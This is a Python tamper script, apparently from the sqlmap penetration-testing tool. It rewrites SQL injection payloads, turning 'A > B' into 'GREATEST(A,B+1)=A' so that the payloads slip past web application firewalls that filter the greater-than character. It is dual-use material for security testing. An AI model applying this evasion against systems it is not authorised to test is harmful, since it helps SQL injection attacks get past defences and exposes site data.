#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import re

from lib.core.enums import PRIORITY

__priority__ = PRIORITY.HIGHEST

def dependencies():
    pass

def tamper(payload, **kwargs):
    """
    Replaces greater than operator ('>') with 'GREATEST' counterpart

    Requirement:
        * MySQL
        * MariaDB
        * PostgreSQL
        * Microsoft SQL Server >= 2022
        * Oracle

    Tested against:
        * MySQL 8.4.9
        * MariaDB 11.8.8
        * PostgreSQL 16.11
        * Microsoft SQL Server 2022
        * Oracle 23ai

    Notes:
        * Useful to bypass weak and bespoke web application firewalls that
          filter the greater than character
        * NOT usable against SQLite, which has no GREATEST() (it overloads
          MAX() for the multi-argument case instead). Microsoft SQL Server
          only gained GREATEST() in 2022

    >>> tamper('1 AND A > B')
    '1 AND GREATEST(A,B+1)=A'
    """

    retVal = payload

    if payload:
        # Note: 'IF(' and 'WHEN (' are for time-based payloads, while the operand has to be a complete expression
        matches = [_ for _ in re.finditer(r"(?i)(?=(\b(?:AND|OR)\s+(?:NOT\s+)?|\bIF\(|\bWHEN\s+\(?)([^><]+?)\s*(?<![<>!])>(?!=)\s*(\w+\b(?!\()|'[^']+'))", payload) if _.group(2).count('(') == _.group(2).count(')')]

        if matches:
            match = matches[-1]
            retVal = "%s%s%s" % (payload[:match.end(1)], "GREATEST(%s,%s+1)=%s" % (match.group(2), match.group(3), match.group(2)), payload[match.end(3):])

    return retVal
